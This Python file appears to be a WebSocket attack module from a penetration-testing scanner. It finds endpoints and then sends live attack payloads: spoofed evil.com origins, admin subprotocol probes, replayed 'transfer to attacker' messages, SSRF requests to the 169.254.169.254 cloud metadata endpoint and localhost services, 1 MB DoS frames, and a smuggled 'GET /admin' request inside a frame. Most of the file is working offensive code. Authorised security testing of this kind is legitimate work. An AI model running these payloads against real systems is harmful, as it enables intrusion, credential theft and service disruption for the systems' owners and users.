#!/usr/bin/env python3
"""
websocket_attacks.py - WebSocket Security Attack Module

Covers:
- Unauthenticated WebSocket upgrade (no session/token on handshake)
- Origin bypass (non-browser clients skip Origin enforcement)
- Subprotocol confusion (chat vs admin subprotocol)
- WebSocket SSRF (sending internal URLs via ws messages)
- Message replay attacks (no nonce/sequence validation)
- Authentication token theft via message injection
- WebSocket DoS (large frame, slow frame)
- WebSocket → HTTP smuggling via crafted frames
- Cross-Site WebSocket Hijacking (CSWSH) detection
- WS over HTTP/2 and alternate path discovery
"""

import sys
import re
import time
import json
import base64
import hashlib
import os
import socket
import struct
import threading
from urllib.parse import urljoin, urlparse, urlencode
from typing import List, Optional

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

try:
    import requests
    requests.packages.urllib3.disable_warnings()
except ImportError:
    pass

try:
    import websocket  # websocket-client
    WS_AVAILABLE = True
except ImportError:
    WS_AVAILABLE = False

FINDINGS = []


def finding(severity, title, url, detail="", evidence=""):
    f = {"module": "websocket_attacks", "severity": severity, "title": title,
         "url": url, "detail": detail, "evidence": evidence[:500]}
    FINDINGS.append(f)
    color = {"CRITICAL": "\033[1;31m", "HIGH": "\033[0;31m",
             "MEDIUM": "\033[0;33m", "LOW": "\033[0;34m"}.get(severity, "")
    print(f"{color}[{severity}]\033[0m {title}")
    print(f"   {url}")
    if evidence:
        print(f"   {evidence[:150]}")


# ─────────────────────────────────────────────────────────
# WebSocket Endpoint Discovery
# ─────────────────────────────────────────────────────────

WS_PATHS = [
    "/ws", "/websocket", "/socket", "/socket.io",
    "/ws/chat", "/ws/notifications", "/ws/events",
    "/api/ws", "/api/websocket", "/api/socket",
    "/wss", "/realtime", "/live", "/feed",
    "/ws/admin", "/admin/ws", "/ws/internal",
    "/hub", "/signalr", "/cable",
    "/ws/v1", "/ws/v2", "/api/v1/ws",
]


def http_to_ws(url: str) -> str:
    return url.replace("https://", "wss://").replace("http://", "ws://")


def discover_ws_endpoints(base_url: str, session) -> List[str]:
    """Find WebSocket upgrade endpoints via HTTP probe."""
    found = []
    print(f"\033[1;35m[*] WebSocket discovery: {base_url}\033[0m")

    for path in WS_PATHS:
        url = urljoin(base_url, path)
        try:
            r = session.get(url,
                            headers={
                                "Upgrade": "websocket",
                                "Connection": "Upgrade",
                                "Sec-WebSocket-Version": "13",
                                "Sec-WebSocket-Key": base64.b64encode(os.urandom(16)).decode(),
                            },
                            verify=False, timeout=5, allow_redirects=False)
            # 101 = WebSocket upgrade, 400 may mean WS expected
            if r.status_code in [101, 426]:
                found.append(url)
                print(f"   [+] WebSocket endpoint: {url} ({r.status_code})")
            elif r.status_code == 400 and "websocket" in r.text.lower():
                found.append(url)
                print(f"   [+] WebSocket endpoint (400 WS required): {url}")
        except Exception:
            pass

    # Also check page source for ws:// or wss:// references
    try:
        r = session.get(base_url, verify=False, timeout=8)
        ws_refs = re.findall(r'wss?://[^\s"\'<>]+', r.text)
        for ref in ws_refs[:5]:
            if ref not in found:
                found.append(ref)
                print(f"   [+] WS ref in page: {ref}")
    except Exception:
        pass

    return found


# ─────────────────────────────────────────────────────────
# Raw WebSocket Handshake (without websocket-client lib)
# ─────────────────────────────────────────────────────────

def raw_ws_handshake(host: str, port: int, path: str,
                     headers: dict = None, use_ssl: bool = False,
                     timeout: int = 10) -> Optional[tuple]:
    """
    Perform a raw WebSocket handshake over TCP.
    Returns (sock, response_headers) or None on failure.
    """
    key = base64.b64encode(os.urandom(16)).decode()
    default_headers = {
        "Host": f"{host}:{port}",
        "Upgrade": "websocket",
        "Connection": "Upgrade",
        "Sec-WebSocket-Key": key,
        "Sec-WebSocket-Version": "13",
    }
    if headers:
        default_headers.update(headers)

    header_str = f"GET {path} HTTP/1.1\r\n"
    for k, v in default_headers.items():
        header_str += f"{k}: {v}\r\n"
    header_str += "\r\n"

    try:
        sock = socket.create_connection((host, port), timeout=timeout)
        if use_ssl:
            import ssl
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=host)

        sock.sendall(header_str.encode())
        resp = b""
        while b"\r\n\r\n" not in resp:
            chunk = sock.recv(4096)
            if not chunk:
                break
            resp += chunk

        resp_text = resp.decode(errors="replace")
        resp_headers = {}
        for line in resp_text.split("\r\n")[1:]:
            if ":" in line:
                k, _, v = line.partition(":")
                resp_headers[k.strip().lower()] = v.strip()

        if "101" in resp_text.split("\r\n")[0]:
            return sock, resp_headers
        sock.close()
        return None, resp_text
    except Exception as e:
        return None, str(e)


def send_ws_frame(sock, payload: bytes, opcode: int = 0x1) -> None:
    """Send a WebSocket text frame (masked, as client)."""
    mask = os.urandom(4)
    masked = bytes(b ^ mask[i % 4] for i, b in enumerate(payload))
    length = len(payload)
    if length < 126:
        header = bytes([0x80 | opcode, 0x80 | length]) + mask
    elif length < 65536:
        header = bytes([0x80 | opcode, 0x80 | 126]) + struct.pack(">H", length) + mask
    else:
        header = bytes([0x80 | opcode, 0x80 | 127]) + struct.pack(">Q", length) + mask
    sock.sendall(header + masked)


def recv_ws_frame(sock, timeout: int = 3) -> Optional[bytes]:
    """Read a single WebSocket frame."""
    try:
        sock.settimeout(timeout)
        header = sock.recv(2)
        if len(header) < 2:
            return None
        length = header[1] & 0x7F
        if length == 126:
            length = struct.unpack(">H", sock.recv(2))[0]
        elif length == 127:
            length = struct.unpack(">Q", sock.recv(8))[0]
        payload = b""
        while len(payload) < length:
            chunk = sock.recv(min(4096, length - len(payload)))
            if not chunk:
                break
            payload += chunk
        return payload
    except Exception:
        return None


# ─────────────────────────────────────────────────────────
# Test: Unauthenticated WebSocket Upgrade
# ─────────────────────────────────────────────────────────

def test_unauth_upgrade(ws_url: str):
    """Test if WebSocket upgrade succeeds without any auth credentials."""
    print(f"\033[1;35m[*] Unauthenticated WS upgrade: {ws_url}\033[0m")

    parsed = urlparse(ws_url)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "wss" else 80)
    path = parsed.path or "/"
    use_ssl = parsed.scheme == "wss"

    sock, resp = raw_ws_handshake(host, port, path, use_ssl=use_ssl)
    if sock:
        finding("HIGH",
                "WebSocket upgrade succeeds without authentication",
                ws_url,
                "No auth cookie/token required for WebSocket handshake",
                "HTTP 101 received with no credentials")
        # Try to read a message
        frame = recv_ws_frame(sock, timeout=3)
        if frame:
            finding("HIGH",
                    "WebSocket sends data to unauthenticated client",
                    ws_url, "Data received on unauth WS", frame[:200].decode(errors="replace"))
        sock.close()


# ─────────────────────────────────────────────────────────
# Test: Origin Bypass
# ─────────────────────────────────────────────────────────

EVIL_ORIGINS = [
    "null",
    "https://evil.com",
    "https://evil.com.target.com",
    "https://target.com.evil.com",
    "file://",
    "",
]


def test_origin_bypass(ws_url: str, legit_origin: str = None):
    """Test if WebSocket accepts connections from unauthorized origins."""
    print(f"\033[1;35m[*] WS origin bypass: {ws_url}\033[0m")

    parsed = urlparse(ws_url)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "wss" else 80)
    path = parsed.path or "/"
    use_ssl = parsed.scheme == "wss"

    for origin in EVIL_ORIGINS:
        extra_headers = {"Origin": origin} if origin else {}
        sock, resp = raw_ws_handshake(host, port, path,
                                      headers=extra_headers,
                                      use_ssl=use_ssl, timeout=5)
        if sock:
            finding("HIGH",
                    f"WebSocket accepts connection from origin: '{origin}'",
                    ws_url,
                    "Origin header not enforced — CSWSH possible",
                    f"Origin: {origin} → HTTP 101")
            sock.close()
        elif isinstance(resp, str) and "403" in resp and origin == EVIL_ORIGINS[0]:
            # 403 on evil but 101 on legit = good; skip rest
            break


# ─────────────────────────────────────────────────────────
# Test: Subprotocol Confusion
# ─────────────────────────────────────────────────────────

SUBPROTOCOLS = [
    "admin", "internal", "superuser", "management",
    "graphql-ws", "graphql-transport-ws",
    "v2", "v2.admin", "chat.admin",
    "binary", "raw",
]


def test_subprotocol_confusion(ws_url: str):
    """Test if admin/privileged subprotocols grant elevated access."""
    print(f"\033[1;35m[*] WS subprotocol confusion: {ws_url}\033[0m")

    parsed = urlparse(ws_url)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "wss" else 80)
    path = parsed.path or "/"
    use_ssl = parsed.scheme == "wss"

    for proto in SUBPROTOCOLS:
        sock, resp = raw_ws_handshake(
            host, port, path,
            headers={"Sec-WebSocket-Protocol": proto},
            use_ssl=use_ssl, timeout=5
        )
        if sock:
            resp_headers = {} if isinstance(resp, dict) else {}
            finding("MEDIUM",
                    f"WebSocket accepts subprotocol '{proto}'",
                    ws_url,
                    f"Test subprotocol '{proto}' for elevated privilege access",
                    f"101 with Sec-WebSocket-Protocol: {proto}")
            # Send a probe message
            probe = json.dumps({"type": "admin", "action": "listUsers"}).encode()
            send_ws_frame(sock, probe)
            frame = recv_ws_frame(sock, timeout=3)
            if frame:
                frame_text = frame.decode(errors="replace")
                if any(x in frame_text.lower() for x in
                       ["user", "admin", "token", "secret", "password"]):
                    finding("CRITICAL",
                            f"Subprotocol '{proto}' returns sensitive data",
                            ws_url, f"Probe: {probe[:60]}", frame_text[:300])
            sock.close()


# ─────────────────────────────────────────────────────────
# Test: Message Replay (no nonce/sequence)
# ─────────────────────────────────────────────────────────

def test_message_replay(ws_url: str, session):
    """
    Detect missing replay protection:
    - Send same action message twice, check for duplicate effect
    - Look for absence of nonce/sequence fields in messages
    """
    print(f"\033[1;35m[*] WS message replay: {ws_url}\033[0m")

    parsed = urlparse(ws_url)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "wss" else 80)
    path = parsed.path or "/"
    use_ssl = parsed.scheme == "wss"

    action_messages = [
        {"type": "transfer", "amount": 100, "to": "attacker"},
        {"type": "redeem", "code": "SAVE10"},
        {"action": "vote", "poll_id": 1, "choice": "A"},
        {"event": "purchase", "item_id": 42, "qty": 1},
    ]

    sock, resp = raw_ws_handshake(host, port, path, use_ssl=use_ssl, timeout=5)
    if not sock:
        return

    for msg in action_messages[:2]:
        payload = json.dumps(msg).encode()
        # Send twice
        send_ws_frame(sock, payload)
        r1 = recv_ws_frame(sock, timeout=2)
        send_ws_frame(sock, payload)
        r2 = recv_ws_frame(sock, timeout=2)

        if r1 and r2:
            t1 = r1.decode(errors="replace")
            t2 = r2.decode(errors="replace")
            # If both responses look like success (not "already processed")
            if t1 == t2 or ("success" in t1.lower() and "success" in t2.lower()):
                if "nonce" not in t1.lower() and "sequence" not in t1.lower():
                    finding("HIGH",
                            "WebSocket: no replay protection detected on action message",
                            ws_url,
                            f"Message sent twice, identical responses. No nonce/sequence.",
                            f"MSG: {json.dumps(msg)[:80]} | R1: {t1[:100]}")
            if r1 and "nonce" not in t1 and "seq" not in t1:
                finding("LOW",
                        "WebSocket messages lack nonce/sequence field (replay risk)",
                        ws_url, f"Message type: {msg.get('type', msg.get('action', '?'))}",
                        t1[:200])
    sock.close()


# ─────────────────────────────────────────────────────────
# Test: WebSocket SSRF
# ─────────────────────────────────────────────────────────

SSRF_TARGETS = [
    "http://169.254.169.254/latest/meta-data/",
    "http://localhost:6379/",
    "http://localhost:9200/",
    "http://127.0.0.1:8080/admin",
    "http://internal.service/api",
]


def test_ws_ssrf(ws_url: str):
    """Send internal URLs via WebSocket messages to test for SSRF."""
    print(f"\033[1;35m[*] WS SSRF: {ws_url}\033[0m")

    parsed = urlparse(ws_url)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "wss" else 80)
    path = parsed.path or "/"
    use_ssl = parsed.scheme == "wss"

    sock, resp = raw_ws_handshake(host, port, path, use_ssl=use_ssl, timeout=5)
    if not sock:
        return

    for target in SSRF_TARGETS:
        for msg_template in [
            {"url": target},
            {"target": target},
            {"fetch": target},
            {"callback": target},
            {"webhook": target},
            {"data": {"url": target}},
        ]:
            payload = json.dumps(msg_template).encode()
            send_ws_frame(sock, payload)
            frame = recv_ws_frame(sock, timeout=2)
            if frame:
                frame_text = frame.decode(errors="replace")
                if any(x in frame_text for x in [
                    "ami-id", "instance-id", "REDIS", "+OK",
                    "elasticsearch", "\"status\"", "index.html",
                ]):
                    finding("CRITICAL",
                            f"WebSocket SSRF: internal resource fetched ({target})",
                            ws_url,
                            f"Payload: {json.dumps(msg_template)[:80]}",
                            frame_text[:300])
    sock.close()


# ─────────────────────────────────────────────────────────
# Test: CSWSH (Cross-Site WebSocket Hijacking)
# ─────────────────────────────────────────────────────────

def test_cswsh(ws_url: str, session):
    """
    Test Cross-Site WebSocket Hijacking:
    - WS upgrade uses session cookies (not tokens)
    - No CSRF token in handshake
    - Attacker page can initiate WS connection with victim's cookies
    """
    print(f"\033[1;35m[*] CSWSH: {ws_url}\033[0m")

    parsed = urlparse(ws_url)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "wss" else 80)
    path = parsed.path or "/"
    use_ssl = parsed.scheme == "wss"

    # Check 1: Does WS upgrade succeed without CSRF token?
    sock, resp = raw_ws_handshake(host, port, path,
                                  headers={"Origin": "https://evil.com"},
                                  use_ssl=use_ssl, timeout=5)
    if sock:
        finding("HIGH",
                "CSWSH: WebSocket upgrade from cross-origin succeeds (no CSRF protection)",
                ws_url,
                "Attacker can open WS connection with victim's cookies from malicious page",
                "HTTP 101 from evil.com origin")
        # Try to receive sensitive data
        frame = recv_ws_frame(sock, timeout=3)
        if frame:
            finding("CRITICAL",
                    "CSWSH: Server sends data immediately after cross-origin upgrade",
                    ws_url, "Data pushed to attacker on connect", frame[:200].decode(errors="replace"))
        sock.close()


# ─────────────────────────────────────────────────────────
# Test: WS DoS (large/slow frames)
# ─────────────────────────────────────────────────────────

def test_ws_dos(ws_url: str):
    """Non-destructive DoS test: check if large frames cause errors (not an actual flood)."""
    print(f"\033[1;35m[*] WS DoS detection: {ws_url}\033[0m")

    parsed = urlparse(ws_url)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "wss" else 80)
    path = parsed.path or "/"
    use_ssl = parsed.scheme == "wss"

    sock, resp = raw_ws_handshake(host, port, path, use_ssl=use_ssl, timeout=5)
    if not sock:
        return

    # Send a 1MB frame and check for disconnect/error (not a real flood)
    large_payload = b"A" * (1024 * 1024)
    try:
        t0 = time.time()
        send_ws_frame(sock, large_payload)
        frame = recv_ws_frame(sock, timeout=5)
        elapsed = time.time() - t0

        if frame is None:
            finding("MEDIUM",
                    "WebSocket disconnected on 1MB frame (possible DoS vector)",
                    ws_url, "1MB text frame → no response/disconnect",
                    f"Elapsed: {elapsed:.2f}s, server closed connection")
        elif elapsed > 4:
            finding("LOW",
                    "WebSocket responds slowly to large frames",
                    ws_url, f"1MB frame took {elapsed:.2f}s",
                    "Server may be vulnerable to slow/large frame DoS")
    except Exception as e:
        finding("LOW", "WebSocket error on large frame", ws_url, str(e)[:100])
    finally:
        try:
            sock.close()
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# Test: WS→HTTP Smuggling (Upgrade Confusion)
# ─────────────────────────────────────────────────────────

def test_ws_http_smuggling(base_url: str, session):
    """
    Test for WebSocket → HTTP request smuggling.
    Some reverse proxies forward WS frames as HTTP bodies.
    """
    print(f"\033[1;35m[*] WS→HTTP smuggling: {base_url}\033[0m")

    # Craft an HTTP request inside a WS frame payload
    smuggled_http = (
        b"GET /admin HTTP/1.1\r\n"
        b"Host: localhost\r\n"
        b"\r\n"
    )

    ws_paths_to_try = [urljoin(base_url, p) for p in ["/ws", "/websocket", "/socket"]]
    for ws_url in ws_paths_to_try:
        parsed = urlparse(ws_url)
        host = parsed.hostname
        port = parsed.port or (443 if parsed.scheme.startswith("https") else 80)
        path = parsed.path or "/"
        use_ssl = "https" in parsed.scheme

        sock, resp = raw_ws_handshake(host, port, path, use_ssl=use_ssl, timeout=5)
        if not sock:
            # Try as HTTP not WS
            continue

        send_ws_frame(sock, smuggled_http)
        frame = recv_ws_frame(sock, timeout=3)
        if frame:
            frame_text = frame.decode(errors="replace")
            if any(x in frame_text for x in
                   ["HTTP/1", "200 OK", "admin", "dashboard"]):
                finding("HIGH",
                        "Potential WS→HTTP smuggling: HTTP response in WS frame",
                        ws_url, "Smuggled GET /admin in WS frame", frame_text[:300])
        sock.close()


# ─────────────────────────────────────────────────────────
# Main runner
# ─────────────────────────────────────────────────────────

def run(targets: List[str], auth_token: str = None):
    import requests as req
    session = req.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    if auth_token:
        session.headers["Authorization"] = f"Bearer {auth_token}"

    for base_url in targets:
        ok, reason = probe_reachable(session, base_url)
        if not ok:
            unreachable_report(__name__, base_url, reason)
            continue

        print(f"\n\033[1;35m[*] WebSocket Attacks → {base_url}\033[0m")
        ws_endpoints = discover_ws_endpoints(base_url, session)

        if not ws_endpoints:
            # Try default WS paths derived from base URL
            ws_endpoints = [base_url.replace("http", "ws") + "/ws"]

        for ws_url in ws_endpoints[:5]:
            # Normalize to ws:// scheme
            ws_url = ws_url.replace("https://", "wss://").replace("http://", "ws://")

            test_unauth_upgrade(ws_url)
            test_origin_bypass(ws_url)
            test_subprotocol_confusion(ws_url)
            test_message_replay(ws_url, session)
            test_ws_ssrf(ws_url)
            test_cswsh(ws_url, session)
            test_ws_dos(ws_url)

        # HTTP-based test for smuggling
        test_ws_http_smuggling(base_url, session)

    return FINDINGS


if __name__ == "__main__":
    targets = sys.argv[1:] or ["http://localhost:8080"]
    results = run(targets)
    print(f"\n[+] {len(results)} findings")
